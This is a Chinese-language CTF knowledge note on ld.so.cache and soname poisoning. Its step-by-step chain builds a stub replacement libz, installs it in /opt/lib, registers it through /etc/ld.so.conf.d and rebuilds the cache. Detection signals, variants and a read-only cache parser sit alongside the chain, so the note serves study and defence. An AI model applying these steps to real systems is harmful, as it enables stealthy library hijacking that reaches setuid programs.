---
title: "CTF Misc - ld.so.cache 与 soname 投毒"
categories: ["misc"]
topics: ["ld.so.cache", "ldconfig", "soname", "动态链接搜索顺序", "glibc-hwcaps", "库劫持对账"]
signals: ["LD_DEBUG=libs 显示某 soname 解析到 /lib 或 /usr/lib 之外", "ldconfig -p 中同一 soname 出现两条记录且首条指向可写目录", "/etc/ld.so.cache 的 mtime 晚于所有 .so 与 .conf", "/etc/ld.so.conf.d/ 下存在 dpkg -S 或 rpm -qf 无归属的 .conf", "库文件 objdump -p 的 SONAME 与文件名不一致", "进程 /proc/<pid>/maps 里出现 /opt、/usr/local、/tmp 下的 libc 或 libz", "/var/cache/ldconfig/aux-cache 与 ldconfig -p 的输出互相矛盾", "setuid 程序行为改变但 LD_PRELOAD 并未设置"]
load_when: "题目给出可疑的 ld.so.conf.d 配置、ldconfig -p 输出、或某个 soname 解析到异常路径的现场，需要判断库替换是否成立、以及如何在不破坏 ABI 的前提下验证时加载。"
---

# CTF Misc - ld.so.cache 与 soname 投毒

> **适用版本**：glibc 2.31–2.42（Debian 11–13、Ubuntu 20.04–24.04、RHEL 8–10、Fedora 40–42、Arch 2024–2026）；内核 5.15–6.15；musl/Alpine 不适用（无 `ld.so.cache`）。
> **最后更新**：2026-12-14
> **覆盖**：`/etc/ld.so.cache` 的二进制格式、`ldconfig` 的重建语义、soname 与符号版本的匹配门槛、以及 cache/aux-cache/包数据库三角对账。
> **参考**：glibc 源码 `elf/cache.c` 与 `elf/dl-cache.c`、man 手册 `ld.so(8)`/`ldconfig(8)`、发行版打包文档。
> **边界**：`knowledge/pwn-ld-audit-preload.md` 讲 `LD_AUDIT`/`LD_PRELOAD` 在 pwn 场景下的利用与环境变量路径；`knowledge/misc-linux-ldpreload-rootkit.md` 讲 preload 型 rootkit 的隐藏与检测；本文只讲“改缓存与 conf，让 soname 解析改道”的持久化面，不重复环境变量那条线。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

判定“是 cache 投毒而不是 preload/patchelf”的关键，是把**解析结果**与**是谁写的 cache**分开看：

- `LD_DEBUG=libs /bin/ls 2>&1 | grep -A2 'find library'` 里某条 `trying file=` 指向 `/lib`、`/usr/lib`、`/usr/lib/<triplet>` 之外的路径，且该路径不在 `LD_LIBRARY_PATH` 中。
- `ldconfig -p | grep -n 'libz.so.1'` 出现同一 soname 的两条记录，首条（优先级更高）指向可写目录；正常发行版同一 soname 在 cache 里通常只有一条有效记录。
- `/etc/ld.so.cache` 的 mtime **晚于** `/etc/ld.so.conf.d/*.conf` 与所有候选 `.so`：说明缓存是在“最后一次配置变更”之后被单独重建的，而发行版的 `ldconfig` 触发点（`dpkg` 的 `ldconfig` trigger）不会产生这种顺序。
- `/etc/ld.so.conf.d/` 下存在 `dpkg -S`（Debian）或 `rpm -qf`（RHEL）查不到归属的 `.conf`；或 `.conf` 里出现 `include` 指向非标准目录。
- 库文件 `objdump -p libX.so.1 | grep SONAME` 与文件名不一致（例如文件叫 `libz.so.1` 但 `SONAME` 是 `libc.so.6`）——这是“单文件多 soname”的混淆手法。
- `/proc/<pid>/maps` 出现 `/opt/...`、`/usr/local/lib/...`、`/tmp/...` 下的 `libc.so.6`、`libz.so.1`、`libssl.so.3`，而该进程并未设置 `LD_LIBRARY_PATH`（`/proc/<pid>/environ` 可验）。
- `/var/cache/ldconfig/aux-cache` 与 `ldconfig -p` 的输出互相矛盾：aux-cache 记录各目录的 `mtime/size/inode`，手工改过 cache 后 aux-cache 仍是旧的，`ldconfig` 可能判定“目录没变”而跳过重建。
- **setuid 程序**行为改变但 `LD_PRELOAD`/`LD_LIBRARY_PATH` 并未设置：secure-execution 模式下 `ld.so` 忽略 `LD_*`，但**仍然查 cache**——这条差异是 cache 投毒相对 preload 的核心优势，也是识别它的最强信号。
- `ldd ./prog` 的结果与 `readelf -d ./prog | grep NEEDED` 对不上：`ldd` 走的是 loader 的解析路径（会读 cache），`readelf` 只读 `DT_NEEDED`。

## 核心知识点

### 缓存文件格式：`glibc-ld.so.cache1.1` 的头部与条目

`/etc/ld.so.cache` 是 `ldconfig` 生成的二进制索引，由 loader 在 `_dl_load_cache_lookup` 里读。新格式（glibc 2.2 起）：

- 头部 48 字节：`char magic[20]`（`"glibc-ld.so.cache1.1"` 含结尾 NUL）+ `uint32 nlibs` + `uint32 len_strings` + `uint32 unused[5]`。
- 条目 24 字节，`nlibs` 条连续排列：`int32 flags`、`uint32 key`、`uint32 value`、`uint32 osversion`、`uint64 hwcap`。`key`/`value` 都是**相对字符串表起始的字节偏移**：`key` 指向 soname，`value` 指向库的绝对路径。
- 字符串表跟在条目之后，长度 `len_strings`；条目越界、偏移越界都会让 loader 直接忽略整个 cache（静默退回默认路径）。
- 旧格式 `"ld.so-1.7.0"`（12 字节 magic）条目只有 12 字节（`flags`/`key`/`value`），现代文件里通常只保留新格式；遇到旧 magic 说明是极老的产物或被刻意构造。
- `flags` 区分 `FLAG_ELF`（0x0001）、`FLAG_ELF_LIBC5`（0x0002）、`FLAG_ELF_LIBC6`（0x0003），具体位定义以 `elf/cache.c` 为准；loader 只接受与其 ABI 匹配的条目。

`hwcap` 字段解释缓存条目对应的硬件能力子目录（`glibc-hwcaps/x86-64-v2/v3/v4`），loader 在多个同 soname 条目里挑“hwcap 最高且兼容”的那条——这决定了**顺序只在 hwcap 相同时才有意义**。

### 搜索顺序：`DT_RPATH`、`LD_LIBRARY_PATH`、`DT_RUNPATH` 与 cache 的优先级

`ld.so` 解析一个 `DT_NEEDED` 的顺序（man `ld.so(8)`）：

1. `DT_RPATH`（仅当二进制没有 `DT_RUNPATH` 时生效，已废弃）
2. `LD_LIBRARY_PATH`（secure-execution 下被忽略）
3. `DT_RUNPATH`（只对**直接依赖**生效，不传递给依赖的依赖）
4. `/etc/ld.so.cache`
5. 默认路径 `/lib`、`/usr/lib`（以及多架构的 `/lib/<triplet>`）

两条推论：

- 对**普通进程**，环境变量排在 cache 前面，所以“只改 cache”反而比设 `LD_LIBRARY_PATH` 更隐蔽（不改变 `environ`，`/proc/<pid>/environ` 干净）。
- 对**setuid/setgid 程序**，`LD_*` 全部被丢弃，cache 是唯一的“可被持久化改写”的入口——这是 cache 投毒的独特价值，也是它最容易被安全团队忽略的原因。

`ldconfig` 侧的“可信目录”是 `/lib`、`/usr/lib` 及其 64 位变体：这些目录下的库即使没写进 `ld.so.conf` 也会进 cache，且会被优先信任。

### 投毒三条路径：改 conf、改 cache、只放同名库

- **路径 A（改 conf）**：在 `/etc/ld.so.conf.d/` 放一个 `.conf`（或往既有文件追加一行目录），`ldconfig` 重建后，该目录下的 `.so` 进 cache。优先级由 conf 中目录出现的先后 + hwcap 共同决定：**同 soname 同 hwcap 时，cache 里先出现的条目胜出**，而条目顺序基本跟随 conf 顺序。
- **路径 B（直接改 cache）**：追加 24 字节条目 + 扩字符串表 + 改 `nlibs`/`len_strings`。难点不是写结构，而是**保持偏移自洽**：任何字符串表插入都会让其后所有 `key`/`value` 偏移失效，所以实务上是“把新字符串追加到表尾，只改新增条目的偏移”。
- **路径 C（只放库）**：不改任何配置，把同名 `.so` 丢进已受信目录（`/usr/local/lib` 需先在 conf 里，`/lib/<triplet>` 需 root）。这是“零配置痕迹”的路线，代价是必须写系统目录。

三条路径的共同前提是**目标 soname 会被某个进程 `DT_NEEDED`**，且该进程的启动条件（systemd unit、cron、登录 shell）可控。脱离“谁在用”的投毒无法验证。

### soname、符号版本与 ABI 兼容门槛

替身库不是“同名即可”：

- **SONAME 必须逐字匹配**的 `DT_NEEDED`，否则 loader 根本不会选中它；用 `-Wl,-soname,libz.so.1` 固定。
- **符号版本**：glibc 程序依赖 `GLIBC_2.2.5`、`GLIBC_2.34` 这类版本节点，替身库必须用版本脚本或 `.symver` 导出同名节点，否则运行期报 `version 'GLIBC_2.34' not found`。
- **符号集合**：只导出目标符号、其余 `local:` 掉，可以用 `-Wl,--version-script=` 控制导出面，既减小体积也减少“替换后别的程序崩”的连带影响。
- **glibc 2.34（2021-08）把 `libpthread`、`libdl`、`librt` 合并进 `libc.so.6`**：这几个 soname 仍以兼容空壳存在，拿它们当劫持入口收益很低（它们不承载实现），更适合当“加载成功但无行为”的诱饵。
- **`DT_RUNPATH` 的 `$ORIGIN`** 是另一条不需要 root 的路：`patchelf --set-rpath '$ORIGIN/lib'` 只影响单二进制，和 cache 投毒是互补关系而非替代。

### 时效性：当前版本窗口与失效分层

| 能力 | 状态 | 版本/年份锚点 |
|---|---|---|
| `ldconfig` 重建 `/etc/ld.so.cache`，loader 读新格式 | 仍然成立 | glibc 2.31–2.42；cache 路径与 magic 未变 |
| secure-execution 下 `LD_*` 被忽略、cache 仍生效 | 仍然成立 | 长期语义；对 setuid 程序仍然适用 |
| 旧 hwcaps 子目录（`/lib/tls`、`/lib/<arch>/`）优先命中 | 已失效 | glibc 2.37（2023-02）移除旧 hwcaps 目录支持，只保留 2.33 引入的 `glibc-hwcaps/<x86-64-vN>`，以 `NEWS` 为准 |
| 手改 cache 后 `ldconfig` 能“补全” | 窗口收窄 | aux-cache 记录目录 `mtime/size/inode`，目录未变时可能跳过重建，手改内容被保留也可能被覆盖 |
| 往 `/usr/local/lib` 投放即生效 | 条件可用 | 取决于 distro 是否在 `ld.so.conf.d` 里预置该目录（Debian/Ubuntu 通常有） |
| 只读 `/usr`（`systemd-sysext`、Silverblue、Ubuntu Core） | 窗口收窄 | 需 remount 或改 `/etc`，2024–2026 的不可变发行版默认如此 |
| 容器内投毒 | 条件可用 | 镜像里 `/etc/ld.so.cache` 常为空或不重建，`ldconfig` 可能不存在 |
| `ld.so.preload` 全局 preload 隐身 | 已失效（噪声） | 主流 EDR 与 `auditd` 规则普遍监控该文件，不属于“低痕迹” |

### 对账面：aux-cache、包数据库与 mtime 三角

- **aux-cache**：`/var/cache/ldconfig/aux-cache` 是二进制辅助缓存，记录每个被扫描目录的 `mtime`、`size`、`inode` 等，`ldconfig` 用它判断“目录是否变化”。手改 `ld.so.cache` 后 aux-cache 不会同步，下一次 `ldconfig` 的行为就取决于目录是否真的变过。
- **包归属**：`dpkg -S /etc/ld.so.conf.d/x.conf`、`rpm -qf` 是零成本判据；`.conf` 无归属 + 内容指向可写目录，基本可以定案。
- **mtime 三角**：`ld.so.cache`、`aux-cache`、`conf` 三者的时间顺序；发行版由 `dpkg`/`rpm` 的 `ldconfig` trigger 触发重建，正常顺序是“包安装 → conf 落地 → cache 重建”，cache 早于 conf 即异常。
- **校验和**：`debsums -c`/`rpm -Va` 覆盖 `/lib`、`/usr/lib` 下的包内 `.so`；把替身库放在 `/usr/local/lib` 或 `/opt` 可以完全绕过这条线——这也是三条路径里 B/C 的主要取舍。
- **枚举**：`ldconfig -p` 是“cache 说了什么”，`find / -name 'lib*.so*'` 是“磁盘上有什么”，两者差集就是候选。

## 攻击链与解题流程

### Step 1：枚举目标 soname 与当前解析结果（只读）

**目的**：先确认“谁依赖什么、现在解析到哪”，避免造出没人用的替身库。

**命令**：

```bash
readelf -d /usr/bin/curl | grep NEEDED
LD_DEBUG=libs /usr/bin/curl --version 2>&1 | grep -E 'find library|trying file'
ldconfig -p | grep -E 'libcurl|libssl|libz\.so'
ldd /usr/bin/curl
```

**失败分支**：`ldd: ./prog: not a dynamic executable` 说明是静态链接或 Go/Rust 静态产物，cache 投毒对它无效，改走 `patchelf`/二进制替换；`LD_DEBUG: command not found` 是环境里 `LD_DEBUG` 被 secure-exec 丢弃（对 setuid 程序正常），换普通程序复测；`ldconfig: command not found` 说明是精简容器，直接读 cache 文件（见工具节的脚本）。

### Step 2：确认写入路径与优先级（只读评估）

**目的**：判断该走 conf、改 cache 还是直接投放，以及会不会被 hwcap 更高的条目抢走。

**命令**：

```bash
cat /etc/ld.so.conf; ls -l /etc/ld.so.conf.d/
grep -rn '^/' /etc/ld.so.conf.d/ 2>/dev/null
ls -ld /usr/local/lib /opt/lib 2>/dev/null
find / -name 'libz.so.1' -printf '%p %s %TY-%Tm-%Td\n' 2>/dev/null
objdump -p /usr/lib/x86_64-linux-gnu/libz.so.1 | grep -E 'SONAME|NEEDED'
```

**失败分支**：`grep: /etc/ld.so.conf.d: Permission denied` 说明目录权限被收紧（部分加固基线 0750），改用 `sudo -l` 确认后读；`find: '/proc' ... Permission denied` 噪声太大，加 `-xdev` 或限定 `/lib /usr/lib /usr/local/lib /opt`；`objdump: ... file format not recognized` 说明命中的是符号链接断链，用 `readlink -f` 追一层。

### Step 3：构造 ABI 兼容的替身库

**目的**：让 loader 愿意选中它、让依赖它的程序不崩——这是“能用”与“能加载”的分界。

**命令**：

```bash
cat > /tmp/shim.c <<'EOF'
/* 最小替身：只证明“被加载”，导出面由 version script 收窄 */
__attribute__((constructor)) static void probe(void) { /* 只做可观测动作 */ }
EOF
cat > /tmp/shim.map <<'EOF'
{ global: zlibVersion; local: *; };
EOF
gcc -shared -fPIC -Wl,-soname,libz.so.1 -Wl,--version-script=/tmp/shim.map \
    -o /tmp/libz.so.1.2.13 /tmp/shim.c
readelf -d /tmp/libz.so.1.2.13 | grep -E 'SONAME|NEEDED'
```

**失败分支**：`readelf: Error: Unable to find version dependency` 说明版本脚本没覆盖依赖方要求的节点，补 `ZLIB_1.2.0 { global: *; };` 这类具名节点；`undefined reference to 'X'` 是导出面漏了必需符号，先 `objdump -T` 原库取全量符号再收窄；`gcc: not found` 时用 `clang`/`cc`，或直接对原库做二进制补丁（代价是校验和必然变）。

### Step 4：注册并重建缓存（最小作用域）

**目的**：让 cache 接受新条目，同时把“谁写入了什么”限制在可回滚的一步。

**命令**：

```bash
install -m 0644 /tmp/shim.conf /etc/ld.so.conf.d/zz-shim.conf   # 内容为 /opt/lib
install -m 0755 /tmp/libz.so.1.2.13 /opt/lib/libz.so.1
ldconfig -v 2>&1 | grep -E 'libz|/opt/lib'
ldconfig -p | grep libz
```

**失败分支**：`ldconfig: Can't stat /opt/lib: No such file or directory` 是 conf 里写了不存在的目录，先建目录；`ldconfig: /opt/lib/libz.so.1 is not a symbolic link` 说明文件名带版本、缺少 `libz.so.1 -> libz.so.1.2.13` 的软链（`ldconfig` 对非软链会告警但仍入缓存，行为随版本不同）；`ldconfig: Cannot create temporary cache file /etc/ld.so.cache~: Read-only file system` 说明 `/etc` 只读，必须先 remount 或改 `-C` 到可写路径并配 `ld.so.preload` 之外的机制（多半走不通，回到路径 C 的评估）。

### Step 5：验证生效并清点残留

**目的**：证明“解析改道”真的发生，并把可被对账的痕迹收敛成清单。

**命令**：

```bash
LD_DEBUG=libs /usr/bin/env 2>&1 | grep -A1 'libz'
lsof -p $$ 2>/dev/null | grep -E 'libz|/opt'
stat -c '%n %s %y' /etc/ld.so.cache /var/cache/ldconfig/aux-cache
dpkg -S /etc/ld.so.conf.d/zz-shim.conf; rpm -qf /etc/ld.so.conf.d/zz-shim.conf
cat /etc/ld.so.cache | head -c 20
```

**失败分支**：`ldd` 显示新路径但真实程序仍走旧库，通常是 `DT_RPATH` 或 `DT_RUNPATH` 排在 cache 前面（用 `readelf -d` 确认），或该程序是静态链接；`ldconfig -p` 里没有新条目但文件存在，是文件名不满足 `lib*.so*` 规则；`dpkg -S` 报 `no path found` 反而确认了“非包管理写入”，此时要么删除，要么接受它作为证据。

## 常见变体与绕过

### 变体 1：`/etc/ld.so.conf.d/*.conf` 追加目录

最“像运维”的路径：只加一行目录，不动 cache 字节。检测差异：`.conf` 无包归属，且 `ldconfig -v` 会把它打印在“扫描目录”列表里。

### 变体 2：手改 cache 字节

直接在字符串表尾部追加路径、在条目区追加 24 字节结构、改头部两个计数。检测差异：条目数与磁盘实际库数量对不上，`ldconfig -p` 与 `find` 的差集异常；格式一旦算错，loader 会**静默忽略整个 cache**，表现为“所有库都退回默认路径”。

### 变体 3：只投放同名库到已受信目录

不改任何配置，靠 `/lib/<triplet>` 或 conf 里已有的 `/usr/local/lib`。检测差异：包校验和（`debsums`/`rpm -Va`）在系统目录会命中；放在 `/usr/local/lib` 则完全绕过校验和，只剩 mtime 与“非包归属”。

### 变体 4：`glibc-hwcaps/x86-64-v3` 子目录优先命中

glibc 2.33+ 支持在库目录下建 `glibc-hwcaps/<平台名>/`，同 soname 的 hwcap 更高者胜出，且**不需要改 conf**（目录在既有搜索路径下）。检测差异：`ldconfig -p` 会显示带 `(hwcap: ...)` 标记的条目，`ld.so` 的调试输出里 `hwcap` 值变化。

### 变体 5：`DT_RUNPATH` 改写（`patchelf`）

只影响单个二进制，不需要 root，也不进 cache。检测差异：`readelf -d` 直接暴露 `RUNPATH`，文件哈希变化；与 cache 投毒的区别是“只有这一个程序中招”。

### 变体 6：`/etc/ld.so.preload` 全局 preload

与 cache 无关，但对所有动态程序生效。检测差异：`ld.so.preload` 文件本身是硬证据，且主流监控会盯它；secure-execution 下对 setuid 程序**不生效**（preload 被忽略）。

### 变体 7：SONAME 与文件名分离的混淆

文件名 `libz.so.1`、SONAME 写 `libcrypto.so.3`，或反之，制造“看起来是 A 实际是 B”的清单。检测差异：`objdump -p`/`readelf -d` 的 `SONAME` 字段与 `basename` 比对，一条命令即可拆穿。

### 变体 8：NSS 模块路径（`libnss_*.so.2`）

`/etc/nsswitch.conf` 决定 `hosts:`/`passwd:` 走哪个 `libnss_*`，库经 `dlopen` 从搜索路径加载。检测差异：`nsswitch.conf` 的 mtime 与内容、`getent` 行为、`strace -e openat` 里 `libnss_` 的打开路径。

### 变体 9：把 cache 指向“同名但不同 inode”的副本

复制原库到可写目录并做微小 patch，cache 指向副本。检测差异：`ldconfig -p` 路径变化、`/proc/<pid>/maps` 的 `(deleted)` 标记、原库哈希不变但进程行为变——这条最容易被“哈希比对”放过。

## 工具与脚本模板

| 工具 | 用途 | 关键参数/说明 |
|---|---|---|
| `ldconfig` | 重建/打印 cache | `-p` 打印；`-v` 详细；`-C <file>` 指定 cache；`-n` 只处理命令行目录且隐含 `-N`（不重建 cache） |
| `ldd` | 展示运行期解析 | 会执行 loader，勿对不可信二进制使用；`-v` 带版本 |
| `LD_DEBUG=libs` | 打印搜索过程 | `libs,symbols,bindings` 组合；secure-exec 下失效 |
| `readelf -d` | 读 `DT_NEEDED`/`RPATH`/`RUNPATH` | `-V` 看符号版本需求 |
| `objdump -p` / `-T` | 读 `SONAME`、动态符号表 | `-T` 输出带版本节点 |
| `patchelf` | 改 `SONAME`/`RPATH` | `--set-soname`、`--set-rpath` |
| `chrpath` | 改/删 `RPATH` | 只对短路径可靠 |
| `gcc` + version script | 造 ABI 兼容替身库 | `-Wl,-soname`、`-Wl,--version-script` |
| `nm -D` / `strings` | 枚举导出与字符串 | 判断替身库是否“太干净” |
| `strace -e openat` | 观察真实打开路径 | 比 `ldd` 更接近事实 |
| `lsof` | 进程打开的库 fd | `-p <pid>` |
| `dpkg -S` / `rpm -qf` | 包归属 | 对 `/usr/local`、`/opt` 直接返回无归属 |

只读解析脚本（打印 cache 条目，不写文件）：

```python
#!/usr/bin/env python3
"""只读：解析 /etc/ld.so.cache 并打印 soname -> path，用于对账。"""
import struct
import sys

NEW_MAGIC = b"glibc-ld.so.cache1.1\x00"
OLD_MAGIC = b"ld.so-1.7.0\x00"

def main(path):
    data = open(path, "rb").read()
    if data.startswith(NEW_MAGIC):
        off = 48
        nlibs, len_str = struct.unpack_from("<II", data, 20)
        strtab = off + 24 * nlibs
        print(f"format=new entries={nlibs} strtab={len_str} file={len(data)}")
        for i in range(nlibs):
            flags, key, value, osver, hwcap = struct.unpack_from("<iiIIQ", data, off + 24 * i)
            end_k = data.index(b"\x00", strtab + key)
            end_v = data.index(b"\x00", strtab + value)
            soname = data[strtab + key:end_k].decode("utf-8", "replace")
            libpath = data[strtab + value:end_v].decode("utf-8", "replace")
            print(f"{i:4d} hwcap=0x{hwcap:016x} {soname:<28} {libpath}")
    elif data.startswith(OLD_MAGIC):
        nlibs, = struct.unpack_from("<I", data, 12)
        print(f"format=old entries={nlibs}（旧格式，无 hwcap/字符串表偏移语义）")
    else:
        print("unknown magic:", data[:20])

if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "/etc/ld.so.cache")
```

脚本只做“读结构 + 打印”，越界时抛异常即说明 cache 结构被破坏——这本身就是结论。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
|---|---|---|
| `error while loading shared libraries: libX.so.1: cannot open shared object file`（退出码 127） | cache 里没有该 soname，或条目偏移算错导致整张表被忽略 | `LD_DEBUG=libs` 看是否根本没有 `find library` 行 |
| `version 'GLIBC_2.34' not found (required by ./prog)` | 替身库没导出对应版本节点 | `readelf -V` 看 `Verneed`/`Verdef`；给替身库补版本脚本 |
| `symbol lookup error: undefined symbol: X` | 导出面收得太窄 | `objdump -T` 原库取符号全集，对照 `nm -D` 差异 |
| 改了 cache 但行为不变 | aux-cache 判定目录未变，或 `ldconfig` 未真正重建 | `ldconfig -p` 对比；删 aux-cache 后重建复测 |
| `ldconfig: /opt/lib/libz.so.1 is not a symbolic link` | 缺 `libz.so.1 -> libz.so.1.2.13` 软链 | `ls -l /opt/lib`，补软链后重跑 |
| setuid 程序不受影响 | 以为 `LD_LIBRARY_PATH` 会生效，实际被 secure-exec 忽略 | 直接查 cache 与 `/etc/ld.so.preload`，别测环境变量 |
| `ldd` 输出与实际不符 | `ldd` 对不可信二进制会执行它，且受 `RPATH` 影响 | 用 `strace -f -e openat` 或 `/proc/<pid>/maps` 交叉验证 |
| `ldconfig -p` 有条目但进程不用 | 该 soname 的 `hwcap` 条目被更高者覆盖，或程序静态链接 | `ld.so --list`/`LD_DEBUG` 看实际选中项 |

## 进阶方向

- 精读 `elf/dl-cache.c` 的 `_dl_cache_libcmp` 与 hwcap 比较逻辑，弄清“同 soname 多条目时到底谁赢”，这决定了手改 cache 的条目该插在哪。
- 拆 `aux-cache`：它是自定义二进制格式，记录目录 `mtime/size/inode`；弄清判定条件才能预测“下一次 `ldconfig` 会不会抹掉改动”。
- 研究 `glibc-hwcaps` 的目录名生成规则（`x86-64-v2/v3/v4`），以及 `--glibc-hwcaps-prepend`/`--glibc-hwcaps-mask` 两个 loader 参数如何改变选择。
- 对比 musl（Alpine、部分容器）的加载路径：无 cache、读 `/etc/ld-musl-<arch>.path`，投毒面完全不同。
- 在只读 `/usr` 的发行版上做同一实验，测量 remount 或 `systemd-sysext` 带来的额外痕迹（`/proc/mounts` 变化、`overlay` 层）。
- 检测侧：写一条 `auditd` 规则盯 `ld.so.cache` 的写入，再评估绕过成本，形成“改动 vs 被记录”的对照表。

## 参考来源

- [ld.so(8) — Linux man-pages](https://man7.org/linux/man-pages/man8/ld.so.8.html)（访问于 2026-12-14）
- [ldconfig(8) — Linux man-pages](https://man7.org/linux/man-pages/man8/ldconfig.8.html)（访问于 2026-12-14）
- [ldd(1) — Linux man-pages](https://man7.org/linux/man-pages/man1/ldd.1.html)（访问于 2026-12-14）
- [glibc: elf/cache.c（cache 文件格式与写入）](https://github.com/bminor/glibc/blob/master/elf/cache.c)（访问于 2026-12-14）
- [glibc: elf/dl-cache.c（loader 侧查找逻辑）](https://github.com/bminor/glibc/blob/master/elf/dl-cache.c)（访问于 2026-12-14）
- [The GNU C Library 手册](https://www.gnu.org/software/libc/manual/)（访问于 2026-12-14）
- [glibc 项目主页（含 NEWS 与版本说明）](https://sourceware.org/glibc/)（访问于 2026-12-14）
- [patchelf 上游仓库](https://github.com/NixOS/patchelf)（访问于 2026-12-14）
